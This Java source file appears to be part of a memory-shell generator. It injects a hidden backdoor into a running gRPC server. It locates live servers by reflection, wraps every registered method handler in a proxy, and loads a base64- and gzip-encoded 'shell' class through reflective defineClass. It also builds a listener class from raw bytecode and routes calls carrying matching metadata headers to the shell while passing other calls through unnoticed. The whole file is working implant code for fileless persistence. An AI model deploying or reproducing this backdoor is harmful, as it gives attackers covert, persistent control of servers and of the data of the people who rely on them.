package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collection;
import java.util.HashMap;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class GrpcServerInterceptorInjector implements InvocationHandler {

    private static String msg = "";
    private static boolean ok = false;

    private Object shell;
    private Object delegateHandler;
    private Class<?> listenerBridgeClass;
    private Method closeMethod;
    private Method sendHeadersMethod;
    private Method sendMessageMethod;
    private Method requestMethod;
    private Method getMessageMethod;
    private Object statusOk;
    private Class<?> metadataClass;
    private Method metadataKeysMethod;
    private Method metadataGetMethod;
    private Class<?> asciiKeyClass;
    private Method asciiKeyOfMethod;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public GrpcServerInterceptorInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] grpc server interceptor ready" : "[-] no active grpc ServerImpl found";
        } catch (Throwable t) {
            msg = "[-] grpc inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    private GrpcServerInterceptorInjector(Object shell, Object delegateHandler, Class<?> listenerBridgeClass, ClassLoader cl) {
        this.shell = shell;
        this.delegateHandler = delegateHandler;
        this.listenerBridgeClass = listenerBridgeClass;
        initGrpcReflection(cl);
    }

    private void initGrpcReflection(ClassLoader cl) {
        try {
            Class<?> callCls = Class.forName("io.grpc.ServerCall", false, cl);
            metadataClass = Class.forName("io.grpc.Metadata", false, cl);
            Class<?> statusCls = Class.forName("io.grpc.Status", false, cl);
            statusOk = statusCls.getField("OK").get(null);
            closeMethod = callCls.getMethod("close", new Class[]{statusCls, metadataClass});
            sendHeadersMethod = callCls.getMethod("sendHeaders", new Class[]{metadataClass});
            sendMessageMethod = callCls.getMethod("sendMessage", new Class[]{Object.class});
            requestMethod = callCls.getMethod("request", new Class[]{Integer.TYPE});
            getMessageMethod = null;
            metadataKeysMethod = metadataClass.getMethod("keys", new Class[0]);
            Class<?> keyCls = Class.forName("io.grpc.Metadata$Key", false, cl);
            metadataGetMethod = metadataClass.getMethod("get", new Class[]{keyCls});
            asciiKeyClass = keyCls;
            asciiKeyOfMethod = keyCls.getMethod("of", new Class[]{String.class,
                    Class.forName("io.grpc.Metadata$AsciiMarshaller", false, cl)});
        } catch (Throwable ignored) {
        }
    }

    private Object activeCall;
    private Map<String, String> activeHeaders;
    private byte[] pendingRaw;
    private boolean pendingStreamMessage;

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        if (method == null && args != null && args.length >= 1 && args[0] instanceof String) {
            return handleListenerEvent((String) args[0], args.length >= 2 ? args[1] : null);
        }
        if (method != null) {
            String name = method.getName();
            if ("equals".equals(name) && args != null && args.length == 1) {
                return Boolean.valueOf(proxy == args[0]);
            }
            if ("hashCode".equals(name) && (args == null || args.length == 0)) {
                return Integer.valueOf(System.identityHashCode(proxy));
            }
            if ("toString".equals(name) && (args == null || args.length == 0)) {
                return "GrpcServerInterceptor[" + getClassName() + "]";
            }
            if ("startCall".equals(name) && args != null && args.length == 2) {
                Object call = args[0];
                Object metadata = args[1];
                Map<String, String> headersMap = extractMetadata(metadata);
                boolean matched = shell != null && shell.equals(new Object[]{"grpc_match", headersMap, null, null});
                if (!matched && delegateHandler != null) {
                    return forwardInvoke(method, delegateHandler, args);
                }
                if (requestMethod != null) {
                    requestMethod.invoke(call, new Object[]{Integer.valueOf(1)});
                }
                Object listener = listenerBridgeClass.newInstance();
                GrpcServerInterceptorInjector dispatcher = new GrpcServerInterceptorInjector(
                        shell, delegateHandler, listenerBridgeClass, call.getClass().getClassLoader());
                dispatcher.activeCall = call;
                dispatcher.activeHeaders = headersMap;
                dispatcher.metadataClass = this.metadataClass;
                dispatcher.sendHeadersMethod = this.sendHeadersMethod;
                dispatcher.sendMessageMethod = this.sendMessageMethod;
                dispatcher.closeMethod = this.closeMethod;
                dispatcher.statusOk = this.statusOk;
                listenerBridgeClass.getField("handler").set(listener, dispatcher);
                return listener;
            }
        }
        if (delegateHandler != null && method != null) {
            return forwardInvoke(method, delegateHandler, args);
        }
        return null;
    }

    private Object handleListenerEvent(String event, Object payload) throws Throwable {
        if ("onMessage".equals(event)) {
            pendingStreamMessage = !(payload instanceof byte[]);
            pendingRaw = extractRawBytes(payload);
        } else if ("onHalfClose".equals(event)) {
            if (pendingRaw != null && shell != null && activeCall != null) {
                Object[] out = new Object[1];
                if (shell.equals(new Object[]{"grpc_call", activeHeaders, pendingRaw, out})
                        && out[0] instanceof byte[]) {
                    byte[] respBytes = (byte[]) out[0];
                    Object respMsg = pendingStreamMessage ? (Object) new ByteArrayInputStream(respBytes) : respBytes;
                    Object emptyMeta = metadataClass.newInstance();
                    sendHeadersMethod.invoke(activeCall, new Object[]{emptyMeta});
                    sendMessageMethod.invoke(activeCall, new Object[]{respMsg});
                    closeMethod.invoke(activeCall, new Object[]{statusOk, metadataClass.newInstance()});
                    return Boolean.TRUE;
                }
            }
            if (activeCall != null && metadataClass != null) {
                sendHeadersMethod.invoke(activeCall, new Object[]{metadataClass.newInstance()});
                closeMethod.invoke(activeCall, new Object[]{statusOk, metadataClass.newInstance()});
            }
        }
        return Boolean.TRUE;
    }

    private static byte[] extractRawBytes(Object msgObj) {
        if (msgObj instanceof byte[]) {
            return (byte[]) msgObj;
        }
        if (msgObj instanceof ByteArrayInputStream) {
            ByteArrayInputStream in = (ByteArrayInputStream) msgObj;
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buf = new byte[1024];
            int n;
            while ((n = in.read(buf, 0, buf.length)) >= 0) {
                out.write(buf, 0, n);
            }
            return out.toByteArray();
        }
        if (msgObj != null) {
            try {
                Method toByteArray = msgObj.getClass().getMethod("toByteArray", new Class[0]);
                Object res = toByteArray.invoke(msgObj, new Object[0]);
                if (res instanceof byte[]) return (byte[]) res;
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findGrpcClassLoader();
        if (cl == null) {
            return false;
        }
        Object shellInstance = loadShell(cl);
        Class<?> listenerBridge = ensureListenerBridgeClass(cl);
        boolean injected = false;

        List<Object> servers = collectGrpcServers(cl);
        for (int i = 0; i < servers.size(); i++) {
            Object server = servers.get(i);
            if (wrapServerRegistry(server, cl, shellInstance, listenerBridge)) {
                injected = true;
            }
        }
        return injected;
    }

    @SuppressWarnings({"unchecked", "rawtypes"})
    private boolean wrapServerRegistry(Object server, ClassLoader cl, Object shellInstance, Class<?> listenerBridge) {
        boolean wrapped = false;
        try {
            Class<?> handlerIface = Class.forName("io.grpc.ServerCallHandler", false, cl);
            Class<?> smdCls = Class.forName("io.grpc.ServerMethodDefinition", false, cl);
            Method withHandler = smdCls.getMethod("withServerCallHandler", new Class[]{handlerIface});
            Method getCallHandler = smdCls.getMethod("getServerCallHandler", new Class[0]);

            for (String regFieldName : new String[]{"registry", "fallbackRegistry"}) {
                Object reg = getFieldValue(server, regFieldName);
                if (reg == null) continue;
                Field methodsField = findField(reg.getClass(), "methods");
                if (methodsField == null) continue;
                methodsField.setAccessible(true);
                Object methodsObj = methodsField.get(reg);
                if (!(methodsObj instanceof Map)) continue;
                Map<?, ?> oldMethods = (Map<?, ?>) methodsObj;
                Map newMethods = new HashMap();
                Iterator<? extends Map.Entry<?, ?>> it = oldMethods.entrySet().iterator();
                while (it.hasNext()) {
                    Map.Entry<?, ?> e = it.next();
                    Object smd = e.getValue();
                    Object origHandler = getCallHandler.invoke(smd, new Object[0]);
                    if (Proxy.isProxyClass(origHandler.getClass())
                            && Proxy.getInvocationHandler(origHandler) instanceof GrpcServerInterceptorInjector) {
                        newMethods.put(e.getKey(), smd);
                        wrapped = true;
                        continue;
                    }
                    Object proxyHandler = Proxy.newProxyInstance(cl, new Class[]{handlerIface},
                            new GrpcServerInterceptorInjector(shellInstance, origHandler, listenerBridge, cl));
                    Object wrappedSmd = withHandler.invoke(smd, new Object[]{proxyHandler});
                    newMethods.put(e.getKey(), wrappedSmd);
                    wrapped = true;
                }
                setFieldValue(reg, methodsField, newMethods);
            }
        } catch (Throwable ignored) {
        }
        return wrapped;
    }

    private Map<String, String> extractMetadata(Object metadata) {
        Map<String, String> map = new LinkedHashMap<String, String>();
        if (metadata == null || metadataKeysMethod == null) return map;
        try {
            Object keysObj = metadataKeysMethod.invoke(metadata, new Object[0]);
            Object asciiMarshaller = metadataClass.getField("ASCII_STRING_MARSHALLER").get(null);
            if (keysObj instanceof Collection) {
                Iterator<?> it = ((Collection<?>) keysObj).iterator();
                while (it.hasNext()) {
                    String k = String.valueOf(it.next());
                    if (k.endsWith("-bin")) continue;
                    Object keyObj = asciiKeyOfMethod.invoke(null, new Object[]{k, asciiMarshaller});
                    Object val = metadataGetMethod.invoke(metadata, new Object[]{keyObj});
                    if (val != null) {
                        map.put(k, String.valueOf(val));
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return map;
    }

    private List<Object> collectGrpcServers(ClassLoader cl) {
        List<Object> servers = new ArrayList<Object>();
        try {
            Class<?> chzCls = Class.forName("io.grpc.InternalChannelz", false, cl);
            Object instance = chzCls.getMethod("instance", new Class[0]).invoke(null, new Object[0]);
            Object serversMap = getFieldValue(instance, "servers");
            if (serversMap instanceof Map) {
                servers.addAll(((Map<?, ?>) serversMap).values());
            }
        } catch (Throwable ignored) {
        }
        return servers;
    }

    private ClassLoader findGrpcClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasGrpcClasses(ctx)) return ctx;
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            if (hasGrpcClasses(t.getContextClassLoader())) return t.getContextClassLoader();
            if (hasGrpcClasses(t.getClass().getClassLoader())) return t.getClass().getClassLoader();
        }
        if (hasGrpcClasses(getClass().getClassLoader())) return getClass().getClassLoader();
        return null;
    }

    private static boolean hasGrpcClasses(ClassLoader cl) {
        if (cl == null) return false;
        try {
            Class.forName("io.grpc.ServerCall$Listener", false, cl);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod(
                    "defineClass", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE});
            defineClass.setAccessible(true);
            clazz = (Class<?>) defineClass.invoke(cl, new Object[]{raw, Integer.valueOf(0), Integer.valueOf(raw.length)});
        }
        return clazz.newInstance();
    }

    private static synchronized Class<?> ensureListenerBridgeClass(ClassLoader cl) throws Exception {
        String bridgeName = "com.noone.grpc.BridgeServerCallListener";
        try {
            return Class.forName(bridgeName, false, cl);
        } catch (ClassNotFoundException ignored) {
        }
        byte[] bytes = buildListenerBridgeBytecode(bridgeName.replace('.', '/'));
        Method defineClass = ClassLoader.class.getDeclaredMethod(
                "defineClass", new Class[]{String.class, byte[].class, Integer.TYPE, Integer.TYPE});
        defineClass.setAccessible(true);
        return (Class<?>) defineClass.invoke(cl, new Object[]{bridgeName, bytes, Integer.valueOf(0), Integer.valueOf(bytes.length)});
    }

    private static byte[] buildListenerBridgeBytecode(String internalName) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        DataOutputStream dos = new DataOutputStream(baos);
        // Minimal JDK 6 (major 50) classfile extending io/grpc/ServerCall$Listener
        dos.writeInt(0xCAFEBABE);
        dos.writeShort(0);
        dos.writeShort(50);

        List<byte[]> cp = new ArrayList<byte[]>();
        cp.add(null); // 1-indexed

        int cThis = addClass(cp, internalName);
        int cSuper = addClass(cp, "io/grpc/ServerCall$Listener");
        int cInvH = addClass(cp, "java/lang/reflect/InvocationHandler");
        int cObj = addClass(cp, "java/lang/Object");

        int uHandler = addUtf8(cp, "handler");
        int uHandlerDesc = addUtf8(cp, "Ljava/lang/reflect/InvocationHandler;");
        int uInit = addUtf8(cp, "<init>");
        int uVoidDesc = addUtf8(cp, "()V");
        int uOnMsg = addUtf8(cp, "onMessage");
        int uOnMsgDesc = addUtf8(cp, "(Ljava/lang/Object;)V");
        int uOnHalf = addUtf8(cp, "onHalfClose");
        int uOnCancel = addUtf8(cp, "onCancel");
        int uCode = addUtf8(cp, "Code");

        int nSuperInit = addNameAndType(cp, uInit, uVoidDesc);
        int mSuperInit = addMethodref(cp, cSuper, nSuperInit);
        int nHandler = addNameAndType(cp, uHandler, uHandlerDesc);
        int fHandler = addFieldref(cp, cThis, nHandler);
        int uInvoke = addUtf8(cp, "invoke");
        int uInvokeDesc = addUtf8(cp, "(Ljava/lang/Object;Ljava/lang/reflect/Method;[Ljava/lang/Object;)Ljava/lang/Object;");
        int nInvoke = addNameAndType(cp, uInvoke, uInvokeDesc);
        int mInvoke = addInterfaceMethodref(cp, cInvH, nInvoke);

        int sOnMsg = addString(cp, "onMessage");
        int sOnHalf = addString(cp, "onHalfClose");
        int sOnCancel = addString(cp, "onCancel");

        dos.writeShort(cp.size());
        for (int i = 1; i < cp.size(); i++) {
            dos.write(cp.get(i));
        }

        dos.writeShort(0x0021); // ACC_PUBLIC | ACC_SUPER
        dos.writeShort(cThis);
        dos.writeShort(cSuper);
        dos.writeShort(0); // interfaces

        // 1 field: public InvocationHandler handler;
        dos.writeShort(1);
        dos.writeShort(0x0001);
        dos.writeShort(uHandler);
        dos.writeShort(uHandlerDesc);
        dos.writeShort(0);

        // 4 methods: <init>, onMessage, onHalfClose, onCancel
        dos.writeShort(4);

        // <init>()V
        writeSimpleMethod(dos, uInit, uVoidDesc, uCode, 1, 1, new byte[]{
                0x2a, // aload_0
                (byte) 0xb7, (byte) (mSuperInit >> 8), (byte) mSuperInit, // invokespecial super.<init>
                (byte) 0xb1 // return
        });

        // onMessage(Object): handler.invoke(this, null, new Object[]{"onMessage", arg1})
        writeSimpleMethod(dos, uOnMsg, uOnMsgDesc, uCode, 8, 2, new byte[]{
                0x2a, // aload_0
                (byte) 0xb4, (byte) (fHandler >> 8), (byte) fHandler, // getfield handler
                0x2a, // aload_0
                0x01, // aconst_null
                0x05, // iconst_2
                (byte) 0xbd, (byte) (cObj >> 8), (byte) cObj, // anewarray Object
                0x59, 0x03, 0x13, (byte) (sOnMsg >> 8), (byte) sOnMsg, 0x53, // dup, iconst_0, ldc_w "onMessage", aastore
                0x59, 0x04, 0x2b, 0x53, // dup, iconst_1, aload_1, aastore
                (byte) 0xb9, (byte) (mInvoke >> 8), (byte) mInvoke, 0x04, 0x00, // invokeinterface
                0x57, // pop
                (byte) 0xb1 // return
        });

        // onHalfClose()V
        writeSimpleMethod(dos, uOnHalf, uVoidDesc, uCode, 8, 1, new byte[]{
                0x2a,
                (byte) 0xb4, (byte) (fHandler >> 8), (byte) fHandler,
                0x2a,
                0x01,
                0x04, // iconst_1
                (byte) 0xbd, (byte) (cObj >> 8), (byte) cObj,
                0x59, 0x03, 0x13, (byte) (sOnHalf >> 8), (byte) sOnHalf, 0x53,
                (byte) 0xb9, (byte) (mInvoke >> 8), (byte) mInvoke, 0x04, 0x00,
                0x57,
                (byte) 0xb1
        });

        // onCancel()V
        writeSimpleMethod(dos, uOnCancel, uVoidDesc, uCode, 8, 1, new byte[]{
                0x2a,
                (byte) 0xb4, (byte) (fHandler >> 8), (byte) fHandler,
                0x2a,
                0x01,
                0x04, // iconst_1
                (byte) 0xbd, (byte) (cObj >> 8), (byte) cObj,
                0x59, 0x03, 0x13, (byte) (sOnCancel >> 8), (byte) sOnCancel, 0x53,
                (byte) 0xb9, (byte) (mInvoke >> 8), (byte) mInvoke, 0x04, 0x00,
                0x57,
                (byte) 0xb1
        });

        dos.writeShort(0); // class attributes
        dos.flush();
        return baos.toByteArray();
    }

    private static void writeSimpleMethod(DataOutputStream dos, int nameIdx, int descIdx, int codeIdx,
                                          int maxStack, int maxLocals, byte[] code) throws IOException {
        dos.writeShort(0x0001);
        dos.writeShort(nameIdx);
        dos.writeShort(descIdx);
        dos.writeShort(1); // 1 attr: Code
        dos.writeShort(codeIdx);
        dos.writeInt(12 + code.length);
        dos.writeShort(maxStack);
        dos.writeShort(maxLocals);
        dos.writeInt(code.length);
        dos.write(code);
        dos.writeShort(0); // exception table
        dos.writeShort(0); // code attributes
    }

    private static int addUtf8(List<byte[]> cp, String s) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        DataOutputStream d = new DataOutputStream(b);
        d.writeByte(1);
        byte[] utf = s.getBytes(StandardCharsets.UTF_8);
        d.writeShort(utf.length);
        d.write(utf);
        cp.add(b.toByteArray());
        return cp.size() - 1;
    }

    private static int addClass(List<byte[]> cp, String name) throws IOException {
        int u = addUtf8(cp, name);
        cp.add(new byte[]{7, (byte) (u >> 8), (byte) u});
        return cp.size() - 1;
    }

    private static int addString(List<byte[]> cp, String val) throws IOException {
        int u = addUtf8(cp, val);
        cp.add(new byte[]{8, (byte) (u >> 8), (byte) u});
        return cp.size() - 1;
    }

    private static int addNameAndType(List<byte[]> cp, int nameIdx, int descIdx) {
        cp.add(new byte[]{12, (byte) (nameIdx >> 8), (byte) nameIdx, (byte) (descIdx >> 8), (byte) descIdx});
        return cp.size() - 1;
    }

    private static int addFieldref(List<byte[]> cp, int clsIdx, int ntIdx) {
        cp.add(new byte[]{9, (byte) (clsIdx >> 8), (byte) clsIdx, (byte) (ntIdx >> 8), (byte) ntIdx});
        return cp.size() - 1;
    }

    private static int addMethodref(List<byte[]> cp, int clsIdx, int ntIdx) {
        cp.add(new byte[]{10, (byte) (clsIdx >> 8), (byte) clsIdx, (byte) (ntIdx >> 8), (byte) ntIdx});
        return cp.size() - 1;
    }

    private static int addInterfaceMethodref(List<byte[]> cp, int clsIdx, int ntIdx) {
        cp.add(new byte[]{11, (byte) (clsIdx >> 8), (byte) clsIdx, (byte) (ntIdx >> 8), (byte) ntIdx});
        return cp.size() - 1;
    }

    private static Object forwardInvoke(Method method, Object target, Object[] args) throws Throwable {
        try {
            return method.invoke(target, args);
        } catch (InvocationTargetException e) {
            throw e.getTargetException();
        }
    }

    private static Field findField(Class<?> cls, String name) {
        while (cls != null && cls != Object.class) {
            try {
                return cls.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) return null;
        Field f = findField(target.getClass(), name);
        if (f == null) return null;
        try {
            f.setAccessible(true);
            return f.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void setFieldValue(Object target, Field f, Object val) throws Exception {
        f.setAccessible(true);
        if (Modifier.isFinal(f.getModifiers())) {
            try {
                Field mod = Field.class.getDeclaredField("modifiers");
                mod.setAccessible(true);
                mod.setInt(f, f.getModifiers() & ~Modifier.FINAL);
            } catch (Throwable ignored) {
            }
        }
        f.set(target, val);
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
